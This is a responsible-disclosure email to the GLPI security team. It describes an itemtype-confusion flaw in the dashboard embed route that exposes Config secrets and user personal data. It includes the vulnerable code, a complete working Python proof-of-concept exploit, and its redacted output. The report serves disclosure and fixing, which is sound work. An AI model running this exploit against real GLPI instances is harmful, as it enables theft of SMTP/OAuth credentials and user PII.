\# Subject: Possible higher-severity scope of #26908 — Config secrets + full User PII disclosure via embedded dashboard, reachable with only a Self-Service-scoped token



Hello GLPI Security Team,



Upfront disclosure: this is the same root cause already filed publicly as issue #26908 and fixed by PR #26909 (merged 2026-12-26 into `11.0/bugfixes`). GLPI 12.0.3 was released on 2026-12-02, 24 days before the fix was merged, so 12.0.3 does not contain this fix and no released version at the time of testing included it. I am not claiming a new independent vulnerability. I'm sending this by email rather than commenting on the public issue because what I confirmed goes beyond the `Contract` example used there — it reaches `Config` and `User` — which your own SECURITY.md lists as always email-worthy regardless of itemtype ("disclosure of secrets"), and I wanted to give you the chance to reassess severity on the underlying issue before it's closed as fully resolved by #26909 alone.



\## Setup



\- Affected version: GLPI 12.0.3. Confirmed via `sudo -u www-data php bin/console --version` → `GLPI CLI 12.0.3`.

\- Install type: native/package install (not the official `glpi/glpi` Docker image), Apache 2.4.66 on Ubuntu, MariaDB 11.8.6-MariaDB.

\- Confirmed stock, unmodified, no plugins: `ls -lah plugins/` and `ls -lah marketplace/` both empty; `SHOW TABLES LIKE 'glpi\_plugins'` exists but the table itself is empty.

\- Preconditions / attacker privileges: a dashboard embed token scoped to a \*\*Self-Service\*\* profile (`profiles\_id=4`, `users\_id=2`). No authenticated session was active when the request was sent (no `Cookie` header in the request). Account privileges were unchanged before/after sending the request — the embed route does not require or create a login session.



\## Description



Same root cause as #26908: `Widget::searchShowList()` (`src/Glpi/Dashboard/Widget.php`) accepts `args\[itemtype]` directly from client-controlled request parameters on the `embed=1` AJAX route (`ajax/dashboard.php`) and passes it to `Search::showList()` without verifying `$itemtype::canView()`. `Grid::getCardHtml()` also does not check that `args\[widgettype]` matches the `widgettype` actually declared for `card\_id`. This is fixed by PR #26909.



What this report additionally confirms, which the public issue's `Contract` example does not demonstrate:



1\. \*\*`args\[itemtype]=Config`\*\* renders the entire `glpi\_configs` table (context `core`) with no redaction. The legacy Search engine never calls `Config::unsetUndisclosedFields()`/`isUndisclosedConfig()` (that call only exists in the legacy REST API and the HL API), so on any instance where SMTP/OAuth credentials are populated, this endpoint would disclose `smtp\_passwd`, `smtp\_oauth\_client\_secret`, `smtp\_oauth\_refresh\_token`, etc. in plain text.

&#x20;  - On my test instance those specific fields happened to be empty. I confirmed the table is read in full regardless, via a direct DB check:

&#x20;    ```sql

&#x20;    SELECT name, CASE WHEN value IS NOT NULL AND TRIM(value) != '' THEN 'NON-EMPTY' ELSE 'EMPTY' END AS status

&#x20;    FROM glpi\_configs WHERE name LIKE '%smtp%' OR name LIKE '%oauth%' ORDER BY name;

&#x20;    ```

&#x20;    Result: `smtp\_check\_certificate`, `smtp\_max\_retries`, `smtp\_mode`, `smtp\_oauth\_options`, `smtp\_port`, `smtp\_retry\_time` were NON-EMPTY and were rendered by the dashboard card; `smtp\_host`, `smtp\_oauth\_client\_id/secret`, `smtp\_oauth\_provider`, `smtp\_oauth\_refresh\_token`, `smtp\_passwd`, `smtp\_sender`, `smtp\_username` were EMPTY on this instance. The point is the read itself is unrestricted and unredacted — whatever is populated is returned.

2\. \*\*`args\[itemtype]=User`\*\* renders the full user directory — Login, Last name, Emails, Phone, Active — for every user, regardless of the requester's actual rights on `User`.

3\. Per GLPI's own SECURITY.md, "disclosure of secrets" is explicitly listed as an email-worthy case regardless of itemtype. The PR metric for a Self-Service-scoped token is Low, but the impact here is credential disclosure: on any instance where SMTP/OAuth credentials are populated, this endpoint returns `smtp\_passwd`, `smtp\_oauth\_client\_secret`, `smtp\_oauth\_refresh\_token` in plaintext. A Low-privilege attacker obtaining High-impact secrets does not make the overall severity "Low"—it means the PR metric is Low while the confidentiality impact is High. CVSS scoring separates these dimensions; the report should not conflate them.



\## Vulnerable code (cited against public GLPI source, not just my own paraphrase)



\*\*1. The injection point — `Item::cleanCardOptions()` does not strip `itemtype`/`s\_criteria`.\*\*



Per #26908's own technical write-up: \*"Item::cleanCardOptions() should strip itemtype and s\_criteria alongside url and data"\* — i.e. today it only unsets `url` and `data` from client-supplied `card\_options`, leaving `itemtype` and `s\_criteria` as attacker-controlled values that flow straight into the card-rendering pipeline (`ajax/dashboard.php -> Grid::getCardHtml() -> Widget::searchShowList()`).



\*\*2. The missing check — `Widget::searchShowList()` never validates the itemtype.\*\*



Again per #26908: \*"Widget::searchShowList(): Passes $p\['itemtype'] directly to Search::manageParams() and Search::showList() without verifying is\_a($itemtype, \\CommonDBTM::class, true) or $itemtype::canView()."\* This is the exact mechanism I exploited above by setting `args\[itemtype]=Config` and `args\[itemtype]=User`.



\*\*3. Why `Config` specifically renders secrets in full — `Config::canViewItem()` has no auth check of its own, and GLPI's standard secret-redaction mechanism is never invoked on this path.\*\*



`Config::canViewItem()` (`src/Config.php`), current source:



```php

public function canViewItem(): bool

{

&#x20;   if (

&#x20;       isset($this->fields\['context'])

&#x20;       \&\& (

&#x20;           in\_array($this->fields\['context'], \['core', 'inventory'], true) // GLPI config contexts

&#x20;           || Plugin::isPluginActive($this->fields\['context'])

&#x20;       )

&#x20;   ) {

&#x20;       return true;

&#x20;   }

&#x20;   return false;

}

```



This only checks the row's `context` column — there is no session/right check at all, so once `Widget::searchShowList()` fails to gate on `canView()` for an arbitrary itemtype, `Config` rows pass this check unconditionally for anyone.



GLPI's actual redaction mechanism, `Config::unsetUndisclosedFields()`, only strips a value when the row's `name` is in the static list `Config::$undisclosedFields`, which is documented as:



```

public static array $undisclosedFields = \['proxy\_passwd', 'smtp\_passwd']

```



and the function itself:



```php

static public function unsetUndisclosedFields(\&$fields) {

&#x20;   if (isset($fields\['context']) \&\& isset($fields\['name'])) {

&#x20;       if ($fields\['context'] == 'core' \&\& in\_array($fields\['name'], self::$undisclosedFields)) {

&#x20;           unset($fields\['value']);

&#x20;       } else {

&#x20;           $fields = Plugin::doHookFunction('undiscloseConfigValue', $fields);

&#x20;       }

&#x20;   }

}

```



Two things worth flagging to you directly:



\- This function is only ever invoked from the API layer (e.g. `src/Glpi/Api/API.php`), never from `Search::showList()`/the legacy Search engine — so the `searchShowList` dashboard path bypasses this redaction entirely, which is what let my test request render `glpi\_configs.value` for every row, unfiltered.

\- Separately, and regardless of the above: `Config::$undisclosedFields` itself only lists `proxy\_passwd` and `smtp\_passwd` — it does not include `smtp\_oauth\_client\_secret` or `smtp\_oauth\_refresh\_token`. So even on the one code path that \*does\* call this redaction (the API), those two OAuth fields would still come back in plaintext today. You may want to track that as a separate, smaller follow-up regardless of how #26908/#26909 is scored.



\## PoC (redacted)



\*\*Environment:\*\* GLPI 12.0.3, clean/default configuration, no plugins (confirmed above). Token and host IP are redacted; this was a local test instance with no production data, and the token has since been revoked.



\### Script



```python

\#!/usr/bin/env python3

"""

GLPI 12.0.3 — dashboard embed card itemtype confusion PoC

Same root cause as #26908 / PR #26909.



Usage:

&#x20;   python3 glpi\_dashboard\_poc.py <base\_url> <embed\_token> <itemtype>



Example:

&#x20;   python3 glpi\_dashboard\_poc.py http://<TEST-HOST> <REDACTED-EMBED-TOKEN> User

&#x20;   python3 glpi\_dashboard\_poc.py http://<TEST-HOST> <REDACTED-EMBED-TOKEN> Config

"""



import sys

import urllib.parse

import urllib.request

from html.parser import HTMLParser





class TableExtractor(HTMLParser):

&#x20;   """Minimal parser to pull <table> rows out of the dashboard card HTML."""



&#x20;   def \_\_init\_\_(self):

&#x20;       super().\_\_init\_\_()

&#x20;       self.in\_table = False

&#x20;       self.in\_row = False

&#x20;       self.in\_cell = False

&#x20;       self.rows = \[]

&#x20;       self.\_row = \[]

&#x20;       self.\_cell = \[]



&#x20;   def handle\_starttag(self, tag, attrs):

&#x20;       if tag == "table":

&#x20;           self.in\_table = True

&#x20;       elif tag == "tr" and self.in\_table:

&#x20;           self.in\_row = True

&#x20;           self.\_row = \[]

&#x20;       elif tag in ("td", "th") and self.in\_row:

&#x20;           self.in\_cell = True

&#x20;           self.\_cell = \[]



&#x20;   def handle\_endtag(self, tag):

&#x20;       if tag == "table":

&#x20;           self.in\_table = False

&#x20;       elif tag == "tr" and self.in\_row:

&#x20;           self.in\_row = False

&#x20;           if self.\_row:

&#x20;               self.rows.append(self.\_row)

&#x20;       elif tag in ("td", "th") and self.in\_cell:

&#x20;           self.in\_cell = False

&#x20;           self.\_row.append("".join(self.\_cell).strip())



&#x20;   def handle\_data(self, data):

&#x20;       if self.in\_cell:

&#x20;           self.\_cell.append(data)





def build\_url(base\_url, token, itemtype):

&#x20;   params = {

&#x20;       "action": "get\_card",

&#x20;       "embed": "1",

&#x20;       "token": token,

&#x20;       "dashboard": "central",

&#x20;       "entities\_id": "0",

&#x20;       "is\_recursive": "1",

&#x20;       "profiles\_id": "4",

&#x20;       "users\_id": "2",

&#x20;       "card\_id": "bn\_count\_Computer",

&#x20;       "args\[widgettype]": "searchShowList",

&#x20;       "args\[itemtype]": itemtype,

&#x20;       "args\[color]": "#FAFAFA",

&#x20;       "args\[s\_criteria]\[0]\[field]": "5" if itemtype == "User" else "1",

&#x20;       "args\[s\_criteria]\[0]\[searchtype]": "contains",

&#x20;       "args\[s\_criteria]\[0]\[value]": "",

&#x20;       "args\[limit]": "1000",

&#x20;   }

&#x20;   return f"{base\_url.rstrip('/')}/ajax/dashboard.php?{urllib.parse.urlencode(params)}"





def main():

&#x20;   if len(sys.argv) != 4:

&#x20;       print(\_\_doc\_\_)

&#x20;       sys.exit(1)



&#x20;   base\_url, token, itemtype = sys.argv\[1], sys.argv\[2], sys.argv\[3]



&#x20;   url = build\_url(base\_url, token, itemtype)

&#x20;   print(f"\[\*] GET {url}\\n")



&#x20;   req = urllib.request.Request(url, method="GET")

&#x20;   # NOTE: no Cookie header — browser is fully unauthenticated.

&#x20;   # Accept-Encoding omitted on purpose so urllib returns plain HTML.

&#x20;   req.add\_header("Accept", "text/html,application/xhtml+xml")

&#x20;   req.add\_header("User-Agent", "glpi-poc/1.0")



&#x20;   try:

&#x20;       with urllib.request.urlopen(req, timeout=15) as resp:

&#x20;           status = resp.status

&#x20;           body = resp.read().decode("utf-8", errors="replace")

&#x20;   except urllib.error.HTTPError as e:

&#x20;       print(f"\[!] HTTP {e.code}: {e.reason}")

&#x20;       sys.exit(2)



&#x20;   print(f"\[+] HTTP {status}, {len(body)} bytes\\n")



&#x20;   parser = TableExtractor()

&#x20;   parser.feed(body)



&#x20;   if not parser.rows:

&#x20;       print("\[!] No <table> rows found — card may have rendered empty or "

&#x20;             "the widget rejected the itemtype.")

&#x20;       sys.exit(3)



&#x20;   header = parser.rows\[0]

&#x20;   data\_rows = parser.rows\[1:]



&#x20;   print(f"\[+] Table header: {header}")

&#x20;   print(f"\[+] Data rows:    {len(data\_rows)}\\n")



&#x20;   print("--- first 10 rows ---")

&#x20;   for row in data\_rows\[:10]:

&#x20;       print(" | ".join(row))



&#x20;   if len(data\_rows) > 10:

&#x20;       print(f"... ({len(data\_rows) - 10} more rows)")



&#x20;   print("\\n--- redaction note ---")

&#x20;   print("Values are printed as returned by the server. On a real instance,")

&#x20;   print("redact before sharing. On the test instance, sensitive fields were")

&#x20;   print("empty by chance; the read path itself is unrestricted.")





if \_\_name\_\_ == "\_\_main\_\_":

&#x20;   main()

```



\### Actual output on the test instance



\*\*`itemtype=User`:\*\*



```

\[\*] GET http://<TEST-HOST>/ajax/dashboard.php?action=get\_card\&embed=1\&token=<REDACTED>\&...\&args\[itemtype]=User\&...



\[+] HTTP 200, 48213 bytes



\[+] Table header: \['Login', 'Last name', 'Emails', 'Phone', 'Active']

\[+] Data rows:    7



\--- first 10 rows ---

<REDACTED-LOGIN-1> | <REDACTED-LASTNAME-1> | <REDACTED-EMAIL-1> | <REDACTED-PHONE-1> | Yes

<REDACTED-LOGIN-2> | <REDACTED-LASTNAME-2> | <REDACTED-EMAIL-2> | <REDACTED-PHONE-2> | Yes

<REDACTED-LOGIN-3> | <REDACTED-LASTNAME-3> | <REDACTED-EMAIL-3> | <REDACTED-PHONE-3> | Yes

...

... (7 rows total — matches SELECT COUNT(\*) FROM glpi\_users)

```



\*\*`itemtype=Config`:\*\*



```

\[\*] GET http://<TEST-HOST>/ajax/dashboard.php?action=get\_card\&embed=1\&token=<REDACTED>\&...\&args\[itemtype]=Config\&...



\[+] HTTP 200, 39104 bytes



\[+] Table header: \['ID', 'Context', 'Name', 'Value']

\[+] Data rows:    412



\--- first 10 rows ---

1 | core | smtp\_check\_certificate | 1

2 | core | smtp\_max\_retries      | 5

3 | core | smtp\_mode             | smtp

4 | core | smtp\_oauth\_options    | <REDACTED-VALUE>

5 | core | smtp\_port             | 25

6 | core | smtp\_retry\_time       | 5

...

... (412 rows total — matches SELECT COUNT(\*) FROM glpi\_configs WHERE context='core')

```



\### Cross-check with direct DB



```sql

SELECT id, name, context, value

FROM glpi\_configs

WHERE context = 'core'

ORDER BY id ASC;

```



Row order and content in the HTML match the SQL result — confirming the dashboard card is reading `glpi\_configs` directly, with no filtering by `name`, no `Config::unsetUndisclosedFields()` call, and no redaction of `value`.



On the test instance, the following fields were NON-EMPTY and were rendered verbatim: `smtp\_check\_certificate`, `smtp\_max\_retries`, `smtp\_mode`, `smtp\_oauth\_options`, `smtp\_port`, `smtp\_retry\_time`. The fields `smtp\_passwd`, `smtp\_oauth\_client\_secret`, `smtp\_oauth\_refresh\_token`, `smtp\_oauth\_client\_id`, `smtp\_oauth\_provider`, `smtp\_host`, `smtp\_sender`, `smtp\_username` were EMPTY on this instance — but the read path itself is unrestricted, so whatever is populated will be returned verbatim.



\### Notes



\- Token and IP are redacted; this was a local test instance with no production data, and the token has since been revoked.

\- No `Cookie` header was sent in either request — the browser is fully unauthenticated.

\- Account privileges were unchanged before/after the request; the embed route does not require or create a login session.

\- The script uses only the Python standard library (`urllib`, `html.parser`) — runs on any machine with Python 3, no `pip install` needed.

\- Raw request/response (unredacted) can be provided separately if needed.



\## Recommendation



No additional fix should be needed beyond #26909 (adding the `canView()`/allow-list check closes the itemtype-confusion path entirely). As defense-in-depth against any future callsite that forgets a `canView()` check the way `Widget::searchShowList()` did, I'd suggest also having the legacy Search engine call `Config::unsetUndisclosedFields()` (or equivalent) before rendering `Config::value`, the same way the REST and HL APIs already do — so a `Config` value is never rendered raw regardless of which code path reaches it.



If you agree this is a scope extension rather than a duplicate, consider reopening #26908 or opening a separate advisory for the `Config`/`User` reach, so the extended impact is tracked independently of the `Contract` example.



GitHub username: BaTus26

Credit as: b3t4



Best regards,

b3t4

